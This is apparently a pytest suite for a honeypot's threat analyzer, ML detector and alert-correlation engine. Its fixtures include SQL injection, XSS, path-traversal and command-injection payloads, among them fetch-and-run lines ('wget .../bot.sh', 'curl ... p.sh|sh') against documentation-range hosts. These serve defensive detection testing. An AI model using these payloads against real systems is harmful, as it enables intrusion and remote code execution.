import hashlib
import re
import sqlite3
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import correlation  # noqa: E402
import database  # noqa: E402
import ml_detector  # noqa: E402
from analyzer import analyze_event  # noqa: E402
from ssh_honeypot import FakeShell  # noqa: E402

BROWSER_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
SHA256_HEX = re.compile(r"^[0-9a-f]{64}$")


@pytest.fixture(autouse=True)
def temp_db(tmp_path, monkeypatch):
    db_path = tmp_path / "test_honeypot.db"
    monkeypatch.setattr(database, "DB_NAME", str(db_path))
    database.init_db()
    return db_path


def query(db_path, sql, params=()):
    conn = sqlite3.connect(db_path)
    conn.row_factory = sqlite3.Row
    try:
        return [dict(row) for row in conn.execute(sql, params).fetchall()]
    finally:
        conn.close()


def ingest(ip, endpoint, payload="", user_agent=BROWSER_UA, service="HTTP"):
    analysis = analyze_event(service, endpoint, payload, user_agent)
    event_id = database.insert_event(
        source_ip=ip,
        source_port=40000,
        service=service,
        endpoint_or_cmd=endpoint,
        payload=payload,
        user_agent=user_agent,
        attack_type=analysis["attack_type"],
        mitre_id=analysis["mitre_id"],
        kill_chain_stage=analysis["kill_chain_stage"],
        cwe_id=analysis["cwe_id"],
        risk_score=analysis["risk_score"],
        ml_score=analysis.get("ml_score", 0.0),
    )
    return correlation.correlate_event(
        source_ip=ip,
        attack_type=analysis["attack_type"],
        mitre_id=analysis["mitre_id"],
        kill_chain_stage=analysis["kill_chain_stage"],
        risk_score=analysis["risk_score"],
        event_id=event_id,
    )


def titles(result):
    return [alert["alert_title"] for alert in result["alerts_created"]]


# Database & forensic integrity

def test_db_fixture_uses_temp_path(temp_db, tmp_path):
    assert Path(database.DB_NAME) == temp_db
    assert temp_db.parent == tmp_path
    assert temp_db.exists()


def test_init_db_creates_expected_tables(temp_db):
    rows = query(temp_db, "SELECT name FROM sqlite_master WHERE type = 'table'")
    assert {"events", "alerts", "incidents"} <= {row["name"] for row in rows}


@pytest.mark.parametrize("table, columns", [
    ("events", {
        "id", "timestamp", "source_ip", "source_port", "service", "endpoint_or_cmd", "payload",
        "user_agent", "attack_type", "mitre_id", "kill_chain_stage", "cwe_id", "risk_score", "evidence_hash",
        "ml_score",
    }),
    ("alerts", {"id", "timestamp", "source_ip", "alert_title", "severity", "event_count", "mitre_id", "status"}),
    ("incidents", {
        "id", "timestamp", "source_ip", "total_risk_score", "summary",
        "recommended_iptables", "recommended_snort", "status",
    }),
])
def test_table_schemas(temp_db, table, columns):
    rows = query(temp_db, f"PRAGMA table_info({table})")
    assert {row["name"] for row in rows} == columns


def test_init_db_is_idempotent(temp_db):
    database.insert_event("192.0.2.1", 1234, "HTTP", "GET /", "")
    database.init_db()
    assert len(database.get_recent_events()) == 1


def test_insert_event_stores_all_fields_with_valid_hash(temp_db):
    timestamp = "2026-12-11T18:00:00+00:00"
    payload = "form: username=admin' OR '1'='1&password=x"
    event_id = database.insert_event(
        source_ip="203.0.113.10",
        source_port=54321,
        service="HTTP",
        endpoint_or_cmd="POST /login",
        payload=payload,
        user_agent="sqlmap/1.7.2#stable",
        attack_type="SQL Injection",
        mitre_id="T1190",
        kill_chain_stage="Exploitation",
        cwe_id="CWE-89",
        risk_score=90,
        timestamp=timestamp,
    )
    assert isinstance(event_id, int) and event_id > 0

    row = query(temp_db, "SELECT * FROM events WHERE id = ?", (event_id,))[0]
    expected = {
        "timestamp": timestamp,
        "source_ip": "203.0.113.10",
        "source_port": 54321,
        "service": "HTTP",
        "endpoint_or_cmd": "POST /login",
        "payload": payload,
        "user_agent": "sqlmap/1.7.2#stable",
        "attack_type": "SQL Injection",
        "mitre_id": "T1190",
        "kill_chain_stage": "Exploitation",
        "cwe_id": "CWE-89",
        "risk_score": 90,
    }
    assert {key: row[key] for key in expected} == expected

    assert SHA256_HEX.match(row["evidence_hash"])
    raw = f"{timestamp}203.0.113.10HTTP{payload}"
    assert row["evidence_hash"] == hashlib.sha256(raw.encode("utf-8")).hexdigest()


def test_insert_event_defaults_timestamp_and_hash(temp_db):
    event_id = database.insert_event("198.51.100.2", 22, "SSH", "whoami", None)
    row = query(temp_db, "SELECT * FROM events WHERE id = ?", (event_id,))[0]
    assert datetime.fromisoformat(row["timestamp"]).tzinfo is not None
    assert row["risk_score"] == 0
    assert SHA256_HEX.match(row["evidence_hash"])


def test_events_ml_score_column_is_real_with_zero_default(temp_db):
    column = {row["name"]: row for row in query(temp_db, "PRAGMA table_info(events)")}["ml_score"]
    assert column["type"] == "REAL"
    assert float(column["dflt_value"]) == 0.0


def test_insert_event_persists_ml_score(temp_db):
    event_id = database.insert_event("203.0.113.20", 1, "HTTP", "GET /search", "query: q=x", ml_score=0.9351)
    row = query(temp_db, "SELECT ml_score FROM events WHERE id = ?", (event_id,))[0]
    assert row["ml_score"] == pytest.approx(0.9351)


@pytest.mark.parametrize("kwargs", [{}, {"ml_score": None}])
def test_insert_event_ml_score_defaults_to_zero(temp_db, kwargs):
    event_id = database.insert_event("203.0.113.21", 1, "HTTP", "GET /", "", **kwargs)
    row = query(temp_db, "SELECT ml_score FROM events WHERE id = ?", (event_id,))[0]
    assert isinstance(row["ml_score"], float)
    assert row["ml_score"] == 0.0


def test_ml_score_does_not_change_evidence_hash(temp_db):
    timestamp = "2026-12-11T18:00:00+00:00"
    low = database.insert_event("192.0.2.7", 1, "HTTP", "GET /", "a=1", timestamp=timestamp, ml_score=0.1)
    high = database.insert_event("192.0.2.7", 1, "HTTP", "GET /", "a=1", timestamp=timestamp, ml_score=0.9)
    hashes = {row["id"]: row["evidence_hash"] for row in query(temp_db, "SELECT id, evidence_hash FROM events")}
    expected = hashlib.sha256(f"{timestamp}192.0.2.7HTTPa=1".encode("utf-8")).hexdigest()
    assert hashes[low] == hashes[high] == expected


def test_ingested_event_stores_analyzer_ml_score(temp_db, monkeypatch):
    monkeypatch.setattr(ml_detector, "predict_malicious_proba", lambda _text: 0.97)
    analysis = analyze_event("HTTP", "GET /search?q=garden+tools", "", BROWSER_UA)
    event_id = database.insert_event(
        "198.51.100.30", 1, "HTTP", "GET /search?q=garden+tools", "",
        attack_type=analysis["attack_type"], risk_score=analysis["risk_score"],
        ml_score=analysis.get("ml_score", 0.0),
    )
    row = query(temp_db, "SELECT attack_type, ml_score FROM events WHERE id = ?", (event_id,))[0]
    assert row == {"attack_type": "ML Anomaly", "ml_score": pytest.approx(0.97)}


def test_init_db_migrates_legacy_events_table(tmp_path, monkeypatch):
    legacy_db = tmp_path / "legacy_honeypot.db"
    conn = sqlite3.connect(legacy_db)
    try:
        conn.execute(
            """
            CREATE TABLE events (
                id INTEGER PRIMARY KEY AUTOINCREMENT, timestamp TEXT, source_ip TEXT,
                source_port INTEGER, service TEXT, endpoint_or_cmd TEXT, payload TEXT,
                user_agent TEXT, attack_type TEXT, mitre_id TEXT, kill_chain_stage TEXT,
                cwe_id TEXT, risk_score INTEGER, evidence_hash TEXT
            )
            """
        )
        conn.execute(
            "INSERT INTO events (timestamp, source_ip, service, payload, evidence_hash) VALUES (?, ?, ?, ?, ?)",
            ("2026-12-01T10:00:00+00:00", "192.0.2.77", "HTTP", "old", "legacyhash"),
        )
        conn.commit()
    finally:
        conn.close()

    monkeypatch.setattr(database, "DB_NAME", str(legacy_db))
    database.init_db()
    database.init_db()

    assert "ml_score" in {row["name"] for row in query(legacy_db, "PRAGMA table_info(events)")}
    legacy_row = query(legacy_db, "SELECT * FROM events WHERE source_ip = ?", ("192.0.2.77",))[0]
    assert legacy_row["ml_score"] == 0.0
    assert legacy_row["evidence_hash"] == "legacyhash"

    new_id = database.insert_event("192.0.2.78", 1, "SSH", "id", "id", ml_score=0.75)
    assert query(legacy_db, "SELECT ml_score FROM events WHERE id = ?", (new_id,))[0]["ml_score"] == 0.75


def test_evidence_hash_changes_when_payload_is_tampered(temp_db):
    timestamp = "2026-12-11T18:00:00+00:00"
    first = database.insert_event("192.0.2.5", 1, "HTTP", "GET /", "a=1", timestamp=timestamp)
    second = database.insert_event("192.0.2.5", 1, "HTTP", "GET /", "a=2", timestamp=timestamp)
    hashes = {row["id"]: row["evidence_hash"] for row in query(temp_db, "SELECT id, evidence_hash FROM events")}
    assert hashes[first] != hashes[second]


def test_alert_status_round_trip(temp_db):
    alert_id = database.insert_alert("192.0.2.10", "Test Alert", "HIGH", event_count=3, mitre_id="T1190")
    assert database.get_alerts()[0]["status"] == "open"

    for status in ("closed", "open"):
        assert database.update_alert_status(alert_id, status) is True
        assert query(temp_db, "SELECT status FROM alerts WHERE id = ?", (alert_id,))[0]["status"] == status


def test_incident_status_round_trip(temp_db):
    incident_id = database.insert_incident("192.0.2.11", 150, "Test incident")
    assert database.get_incidents()[0]["status"] == "open"

    for status in ("closed", "open"):
        assert database.update_incident_status(incident_id, status) is True
        assert query(temp_db, "SELECT status FROM incidents WHERE id = ?", (incident_id,))[0]["status"] == status


def test_status_update_normalizes_input(temp_db):
    alert_id = database.insert_alert("192.0.2.12", "Test Alert", "LOW")
    assert database.update_alert_status(alert_id, "  CLOSED ") is True
    assert database.get_alerts()[0]["status"] == "closed"


@pytest.mark.parametrize("status", ["resolved", "", None])
def test_status_update_rejects_invalid_values(temp_db, status):
    alert_id = database.insert_alert("192.0.2.13", "Test Alert", "LOW")
    with pytest.raises(ValueError):
        database.update_alert_status(alert_id, status)
    assert database.get_alerts()[0]["status"] == "open"


def test_status_update_unknown_id_returns_false(temp_db):
    assert database.update_alert_status(9999, "closed") is False
    assert database.update_incident_status(9999, "closed") is False


# Threat analyzer

@pytest.mark.parametrize("service, endpoint, payload, attack_type, mitre_id, cwe_id, low, high", [
    ("HTTP", "POST /login", "form: username=admin' OR '1'='1&password=x",
     "SQL Injection", "T1190", "CWE-89", 80, 89),
    ("HTTP", "GET /products?id=1 UNION SELECT username,password FROM users", "",
     "SQL Injection", "T1190", "CWE-89", 80, 89),
    ("HTTP", "POST /login", "form: username=admin%27%20OR%201%3D1--&password=x",
     "SQL Injection", "T1190", "CWE-89", 80, 89),
    ("HTTP", "GET /search", "query: q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E",
     "XSS", "T1059.007", "CWE-79", 60, 79),
    ("HTTP", "GET /search?q=<img src=x onerror=alert(1)>", "",
     "XSS", "T1059.007", "CWE-79", 60, 79),
    ("HTTP", "GET /download", "query: file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
     "Path Traversal", "T1083", "CWE-22", 75, 85),
    ("HTTP", "GET /files?name=..\\..\\windows\\win.ini", "",
     "Path Traversal", "T1083", "CWE-22", 75, 85),
    ("SSH", "cat ../../etc/shadow", "cat ../../etc/shadow",
     "Path Traversal", "T1083", "CWE-22", 75, 85),
    ("HTTP", "GET /ping", "query: host=127.0.0.1%3B%20cat%20%2Fetc%2Fpasswd",
     "Command Injection", "T1059", "CWE-78", 90, 100),
    ("HTTP", "POST /api/exec", "body: cmd=127.0.0.1 && whoami",
     "Command Injection", "T1059", "CWE-78", 90, 100),
    ("SSH", "whoami", "whoami", "Command Injection", "T1059", "CWE-78", 90, 100),
    ("SSH", "wget http://203.0.113.66/bot.sh", "wget http://203.0.113.66/bot.sh",
     "Command Injection", "T1059", "CWE-78", 90, 100),
    ("HTTP", "GET /.env", "", "Directory Probing", "T1595.003", "CWE-538", 40, 59),
    ("HTTP", "GET /wp-admin/", "", "Directory Probing", "T1595.003", "CWE-538", 40, 59),
    ("HTTP", "GET /phpmyadmin", "", "Directory Probing", "T1595.003", "CWE-538", 40, 59),
    ("HTTP", "POST /login", "form: username=j.doe&password=Winter2026!",
     "Credential Access", "T1110", "CWE-307", 30, 49),
    ("HTTP", "POST /", "form: email=ops@example.com&passwd=hunter2",
     "Credential Access", "T1110", "CWE-307", 30, 49),
    ("HTTP", "GET /", "", "Normal / Recon", "T1595", "N/A", 0, 20),
    ("SSH", "ls -la", "ls -la", "Normal / Recon", "T1595", "N/A", 0, 20),
    ("SSH", "SSH LOGIN", "username=root&password=toor", "Normal / Recon", "T1595", "N/A", 0, 20),
])
def test_analyzer_classification(service, endpoint, payload, attack_type, mitre_id, cwe_id, low, high):
    result = analyze_event(service, endpoint, payload, BROWSER_UA)
    assert result["attack_type"] == attack_type
    assert result["mitre_id"] == mitre_id
    assert result["cwe_id"] == cwe_id
    assert low <= result["risk_score"] <= high


def test_analyzer_returns_expected_keys():
    result = analyze_event("HTTP", "GET /", "", BROWSER_UA)
    assert set(result) == {"attack_type", "mitre_id", "kill_chain_stage", "cwe_id", "risk_score", "ml_score"}


@pytest.mark.parametrize("endpoint, payload, stage", [
    ("GET /ping", "query: host=x;id", "Execution"),
    ("GET /products?id=1 UNION SELECT 1", "", "Exploitation"),
    ("GET /.git/config", "", "Reconnaissance"),
    ("POST /login", "form: username=a&password=b", "Credential Access"),
])
def test_analyzer_kill_chain_stage(endpoint, payload, stage):
    assert analyze_event("HTTP", endpoint, payload, BROWSER_UA)["kill_chain_stage"] == stage


def test_command_injection_outranks_other_rules():
    result = analyze_event("HTTP", "GET /download", "query: file=../../etc/passwd;cat /etc/shadow", BROWSER_UA)
    assert result["attack_type"] == "Command Injection"


@pytest.mark.parametrize("endpoint, payload, scanner_ua", [
    ("POST /login", "form: username=admin' OR '1'='1&password=x", "sqlmap/1.7.2#stable (https://sqlmap.org)"),
    ("POST /login", "form: username=admin&password=123456", "Mozilla/4.0 (Hydra)"),
    ("GET /admin", "", "gobuster/3.6"),
    ("GET /.env", "", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)"),
])
def test_scanner_user_agent_adds_bonus(endpoint, payload, scanner_ua):
    baseline = analyze_event("HTTP", endpoint, payload, BROWSER_UA)
    flagged = analyze_event("HTTP", endpoint, payload, scanner_ua)
    assert flagged["attack_type"] == baseline["attack_type"]
    assert flagged["risk_score"] == baseline["risk_score"] + 5


def test_scanner_bonus_is_capped_at_100():
    result = analyze_event("SSH", "whoami", "whoami", "sqlmap/1.7")
    assert result["risk_score"] == 100


@pytest.mark.parametrize("scanner_ua", ["sqlmap/1.7", "Mozilla/4.0 (Hydra)", "gobuster/3.6", "Nmap Scripting Engine"])
def test_scanner_on_benign_request_is_automated_scanning(scanner_ua):
    result = analyze_event("HTTP", "GET /", "", scanner_ua)
    assert result["attack_type"] == "Automated Scanning"
    assert result["mitre_id"] == "T1595"
    assert result["risk_score"] == 45
    assert result["risk_score"] > analyze_event("HTTP", "GET /", "", BROWSER_UA)["risk_score"]


@pytest.mark.parametrize("endpoint, payload", [
    ("GET /", ""),
    ("GET /index.html", ""),
    ("GET /search", "query: q=wireless+headphones&page=2"),
    ("GET /products?id=42&sort=price_asc", ""),
    ("POST /contact", "form: name=Jane Doe&email=jane@example.com&message=Hello, I would like a quote."),
    ("GET /blog/2026/12/security-tips", ""),
    ("GET /static/js/app.min.js", ""),
])
def test_benign_requests_stay_low_risk(endpoint, payload):
    result = analyze_event("HTTP", endpoint, payload, BROWSER_UA)
    assert result["attack_type"] == "Normal / Recon"
    assert result["risk_score"] < correlation.HIGH_RISK_THRESHOLD
    assert result["risk_score"] <= 20


@pytest.mark.parametrize("endpoint, payload", [(None, None), ("", ""), ("   ", "")])
def test_analyzer_handles_empty_input(endpoint, payload):
    result = analyze_event("HTTP", endpoint, payload, None)
    assert result["attack_type"] == "Normal / Recon"


@pytest.mark.parametrize("use_ml", [True, False])
@pytest.mark.parametrize("endpoint, payload", [
    ("GET /health?q=how+much+sleep+(8+hours)", ""),
    ("POST /comment", "form: text=Great article -- thanks!"),
    ("GET /blog/configuring-nginx-reverse-proxy", ""),
])
def test_fixed_false_positives_stay_normal(endpoint, payload, use_ml):
    result = analyze_event("HTTP", endpoint, payload, BROWSER_UA, use_ml=use_ml)
    assert result["attack_type"] == "Normal / Recon"


@pytest.mark.parametrize("endpoint, payload, attack_type", [
    ("GET /item?id=1 AND sleep(5)", "", "SQL Injection"),
    ("POST /login", "form: username=admin'--&password=x", "SQL Injection"),
    ("GET /config.php", "", "Directory Probing"),
])
def test_tightened_rules_still_catch_attacks(endpoint, payload, attack_type):
    result = analyze_event("HTTP", endpoint, payload, BROWSER_UA, use_ml=False)
    assert result["attack_type"] == attack_type


# ML detector

OBFUSCATED_PAYLOADS = [
    "GET /view?doc=%253Cimg%2520src%253Dx%2520onpointerdown%253Deval(atob('ZmV0Y2goMSk='))%253E",
    "GET /api/run?task=report%0acurl%20-s%20http://198.51.100.99/p.sh|sh",
    "GET /static/..%c0%af..%c0%af..%c0%afetc%c0%afgroup",
]
BENIGN_QUERIES = [
    "GET /search?q=garden+tools",
    "GET /category/books?page=3",
    "GET /help/articles/reset-email",
]


def test_ml_proba_is_float_in_unit_interval():
    for text in OBFUSCATED_PAYLOADS + BENIGN_QUERIES + ["", "   "]:
        score = ml_detector.predict_malicious_proba(text)
        assert isinstance(score, float)
        assert 0.0 <= score <= 1.0


def test_ml_proba_is_deterministic():
    for text in OBFUSCATED_PAYLOADS + BENIGN_QUERIES:
        scores = {ml_detector.predict_malicious_proba(text) for _ in range(3)}
        assert len(scores) == 1


def test_ml_retraining_is_reproducible():
    texts, labels = ml_detector.training_corpus()
    first = ml_detector.build_pipeline().fit(texts, labels)
    second = ml_detector.build_pipeline().fit(texts, labels)
    sample = OBFUSCATED_PAYLOADS + BENIGN_QUERIES
    assert first.predict_proba(sample).tolist() == second.predict_proba(sample).tolist()


def test_ml_scores_obfuscated_above_benign():
    lowest_attack = min(ml_detector.predict_malicious_proba(text) for text in OBFUSCATED_PAYLOADS)
    highest_benign = max(ml_detector.predict_malicious_proba(text) for text in BENIGN_QUERIES)
    assert lowest_attack > highest_benign


def test_use_ml_false_bypasses_detector(monkeypatch):
    def fail(_text):
        raise AssertionError("ML detector must not be called when use_ml=False")

    monkeypatch.setattr(ml_detector, "predict_malicious_proba", fail)
    result = analyze_event("HTTP", OBFUSCATED_PAYLOADS[0], "", BROWSER_UA, use_ml=False)
    assert result["ml_score"] == 0.0
    assert result["attack_type"] != "ML Anomaly"


def test_ml_fallback_classifies_when_rules_miss(monkeypatch):
    monkeypatch.setattr(ml_detector, "predict_malicious_proba", lambda _text: 0.97)
    result = analyze_event("HTTP", "GET /search?q=garden+tools", "", BROWSER_UA)
    assert result["attack_type"] == "ML Anomaly"
    assert result["mitre_id"] == "T1027"
    assert result["cwe_id"] == "CWE-20"
    assert result["kill_chain_stage"] == "Exploitation"
    assert 55 <= result["risk_score"] <= 85
    assert result["ml_score"] == 0.97


def test_ml_does_not_override_rule_match(monkeypatch):
    monkeypatch.setattr(ml_detector, "predict_malicious_proba", lambda _text: 0.99)
    result = analyze_event("SSH", "whoami", "whoami", BROWSER_UA)
    assert result["attack_type"] == "Command Injection"


def test_ml_below_threshold_stays_normal(monkeypatch):
    monkeypatch.setattr(ml_detector, "predict_malicious_proba", lambda _text: ml_detector.DEFAULT_THRESHOLD - 0.01)
    result = analyze_event("HTTP", "GET /search?q=garden+tools", "", BROWSER_UA)
    assert result["attack_type"] == "Normal / Recon"


# SSH fake shell

@pytest.mark.parametrize("line, expected", [
    ("whoami; id", ["whoami", "id"]),
    ("python3 -c 'import os;os.system(\"id\")'", ["python3 -c 'import os;os.system(\"id\")'"]),
])
def test_split_chain_respects_quotes(line, expected):
    assert FakeShell.split_chain(line) == expected


# Correlation engine

def test_benign_event_creates_nothing(temp_db):
    result = ingest("192.0.2.99", "GET /")
    assert result["alerts_created"] == []
    assert result["incident_created"] is False
    assert result["incident_id"] is None
    assert database.get_alerts() == [] and database.get_incidents() == []


def test_correlate_event_return_structure(temp_db):
    result = ingest("192.0.2.98", "GET /")
    assert set(result) == {"event_id", "source_ip", "alerts_created", "incident_created", "incident_id"}
    assert result["source_ip"] == "192.0.2.98"
    assert isinstance(result["event_id"], int)


def test_high_risk_sqli_creates_high_alert(temp_db):
    result = ingest("198.51.100.7", "POST /login", "form: username=admin' OR '1'='1&password=x")
    assert len(result["alerts_created"]) == 1
    alert = result["alerts_created"][0]
    assert alert["severity"] == "HIGH"
    assert alert["mitre_id"] == "T1190"
    assert alert["event_count"] == 1
    assert alert["alert_title"] == "High-Risk Attack: SQL Injection (T1190)"
    assert result["incident_created"] is False

    stored = database.get_alerts()
    assert len(stored) == 1
    assert stored[0]["id"] == alert["id"]
    assert stored[0]["source_ip"] == "198.51.100.7"
    assert stored[0]["status"] == "open"


def test_high_risk_command_injection_creates_critical_alert(temp_db):
    result = ingest("198.51.100.8", "whoami", "whoami", service="SSH")
    assert [alert["severity"] for alert in result["alerts_created"]] == ["CRITICAL"]
    assert result["alerts_created"][0]["mitre_id"] == "T1059"


@pytest.mark.parametrize("risk_score, expected", [(69, []), (70, ["HIGH"]), (89, ["HIGH"]), (90, ["CRITICAL"])])
def test_high_risk_thresholds(temp_db, risk_score, expected):
    result = correlation.correlate_event("192.0.2.50", "XSS", "T1059.007", "Exploitation", risk_score)
    assert [alert["severity"] for alert in result["alerts_created"]] == expected


def test_directory_probing_burst_triggers_alert_once(temp_db):
    ip = "192.0.2.33"
    paths = ["/.env", "/.git/config", "/wp-admin/", "/phpmyadmin", "/backup", "/server-status"]
    results = [ingest(ip, f"GET {path}", user_agent="gobuster/3.6") for path in paths]

    for result in results[:4]:
        assert result["alerts_created"] == []
    assert titles(results[4]) == [correlation.SCAN_BURST_TITLE]
    burst = results[4]["alerts_created"][0]
    assert burst["severity"] == "MEDIUM"
    assert burst["mitre_id"] == "T1595.003"
    assert burst["event_count"] == 5
    assert results[5]["alerts_created"] == []

    stored = database.get_alerts()
    assert [alert["alert_title"] for alert in stored] == [correlation.SCAN_BURST_TITLE]
    assert not any(result["incident_created"] for result in results)


def test_login_brute_force_triggers_alert_once(temp_db):
    ip = "203.0.113.50"
    results = [
        ingest(ip, "POST /login", f"form: username=admin&password=guess{i}", user_agent="Mozilla/4.0 (Hydra)")
        for i in range(7)
    ]

    for result in results[:4]:
        assert result["alerts_created"] == []
    assert titles(results[4]) == [correlation.BRUTE_FORCE_TITLE]
    alert = results[4]["alerts_created"][0]
    assert alert["severity"] == "HIGH"
    assert alert["mitre_id"] == "T1110"
    assert alert["event_count"] == 5
    assert all(result["alerts_created"] == [] for result in results[5:])
    assert len(database.get_alerts()) == 1
    assert database.get_incidents() == []


def test_ssh_login_brute_force_triggers_alert(temp_db):
    ip = "203.0.113.51"
    results = []
    for i in range(5):
        event_id = database.insert_event(
            ip, 50000 + i, "SSH", "SSH LOGIN", f"username=root&password=pw{i}",
            attack_type="Credential Access", mitre_id="T1110",
            kill_chain_stage="Credential Access", cwe_id="CWE-307", risk_score=40,
        )
        results.append(correlation.correlate_event(ip, "Credential Access", "T1110", "Credential Access", 40, event_id))
    assert titles(results[-1]) == [correlation.BRUTE_FORCE_TITLE]


def test_burst_ignores_events_outside_window(temp_db):
    ip = "192.0.2.34"
    old = (datetime.now(timezone.utc) - timedelta(minutes=10)).isoformat()
    for _ in range(4):
        database.insert_event(
            ip, 1, "HTTP", "GET /.env", "", attack_type="Directory Probing",
            mitre_id="T1595.003", kill_chain_stage="Reconnaissance", risk_score=50, timestamp=old,
        )
    result = ingest(ip, "GET /admin")
    assert result["alerts_created"] == []


def test_burst_counts_in_memory_event_without_id(temp_db):
    ip = "192.0.2.35"
    for _ in range(4):
        database.insert_event(
            ip, 1, "HTTP", "GET /.env", "", attack_type="Directory Probing",
            mitre_id="T1595.003", kill_chain_stage="Reconnaissance", risk_score=50,
        )
    result = correlation.correlate_event(ip, "Directory Probing", "T1595.003", "Reconnaissance", 50)
    assert titles(result) == [correlation.SCAN_BURST_TITLE]
    assert result["event_id"] is None


def test_two_alerts_escalate_to_open_incident(temp_db):
    ip = "198.51.100.7"
    first = ingest(ip, "POST /login", "form: username=admin' OR '1'='1&password=x")
    assert first["incident_created"] is False

    second = ingest(ip, "GET /ping", "query: host=127.0.0.1;cat /etc/passwd")
    assert second["incident_created"] is True

    incidents = database.get_incidents()
    assert len(incidents) == 1
    incident = incidents[0]
    assert incident["id"] == second["incident_id"]
    assert incident["source_ip"] == ip
    assert incident["status"] == "open"
    assert incident["total_risk_score"] == 85 + 95
    assert incident["summary"].startswith("[CRITICAL]")
    for token in ("SQL Injection", "Command Injection", "T1190", "T1059", ip):
        assert token in incident["summary"]

    assert incident["recommended_iptables"] == f"iptables -A INPUT -s {ip} -j DROP"

    snort = incident["recommended_snort"]
    assert snort.startswith(f"alert ip {ip} any -> $HOME_NET any (")
    assert snort.endswith("rev:1;)")
    assert f'msg:"Honeypot incident - hostile source {ip}";' in snort
    sid = int(re.search(r"sid:(\d+);", snort).group(1))
    assert 1_000_000 <= sid < 1_900_000


def test_distinct_attack_types_escalate_without_alerts(temp_db):
    ip = "192.0.2.60"
    first = ingest(ip, "GET /.env")
    assert first["incident_created"] is False

    second = ingest(ip, "POST /login", "form: username=admin&password=admin")
    assert second["alerts_created"] == []
    assert second["incident_created"] is True

    incident = database.get_incidents()[0]
    assert incident["summary"].startswith("[MEDIUM]")
    assert incident["total_risk_score"] == 50 + 40
    assert ip in incident["recommended_iptables"]
    assert ip in incident["recommended_snort"]


def test_snort_sid_is_deterministic_per_ip():
    assert correlation._snort_sid("10.0.0.1") == correlation._snort_sid("10.0.0.1")
    assert correlation._snort_sid("10.0.0.1") != correlation._snort_sid("10.0.0.2")
    assert correlation._snort_sid("not-an-ip") == correlation.SNORT_SID_BASE


def test_open_incident_is_not_duplicated(temp_db):
    ip = "198.51.100.9"
    ingest(ip, "POST /login", "form: username=admin' OR '1'='1&password=x")
    escalated = ingest(ip, "whoami", "whoami", service="SSH")
    assert escalated["incident_created"] is True
    alerts_before = len(database.get_alerts())

    follow_ups = [
        ingest(ip, "GET /download", "query: file=../../../etc/passwd"),
        ingest(ip, "GET /search", "query: q=<script>alert(1)</script>"),
        *[ingest(ip, f"GET /admin/{i}") for i in range(5)],
    ]

    for result in follow_ups:
        assert result["incident_created"] is False
        assert result["incident_id"] is None

    alerts = database.get_alerts()
    new_titles = [alert["alert_title"] for alert in alerts[: len(alerts) - alerts_before]]
    assert sorted(new_titles) == sorted([
        "High-Risk Attack: Path Traversal (T1083)",
        "High-Risk Attack: XSS (T1059.007)",
        correlation.SCAN_BURST_TITLE,
    ])

    incidents = database.get_incidents()
    assert len(incidents) == 1
    assert incidents[0]["id"] == escalated["incident_id"]
    assert len(database.get_recent_events(limit=100)) == 2 + len(follow_ups)


def test_closed_incident_allows_re_escalation(temp_db):
    ip = "198.51.100.10"
    ingest(ip, "POST /login", "form: username=admin' OR '1'='1&password=x")
    first = ingest(ip, "whoami", "whoami", service="SSH")
    assert first["incident_created"] is True

    assert database.update_incident_status(first["incident_id"], "closed") is True
    second = ingest(ip, "GET /download", "query: file=../../etc/passwd")
    assert second["incident_created"] is True
    assert second["incident_id"] != first["incident_id"]

    third = ingest(ip, "GET /download", "query: file=../../etc/shadow")
    assert third["incident_created"] is False

    statuses = sorted(incident["status"] for incident in database.get_incidents())
    assert statuses == ["closed", "open"]


def test_correlation_is_isolated_per_ip(temp_db):
    attacker, bystander = "198.51.100.11", "192.0.2.200"
    ingest(attacker, "POST /login", "form: username=admin' OR '1'='1&password=x")
    ingest(attacker, "whoami", "whoami", service="SSH")

    result = ingest(bystander, "GET /.env")
    assert result["alerts_created"] == []
    assert result["incident_created"] is False
    assert {incident["source_ip"] for incident in database.get_incidents()} == {attacker}
    assert {alert["source_ip"] for alert in database.get_alerts()} == {attacker}
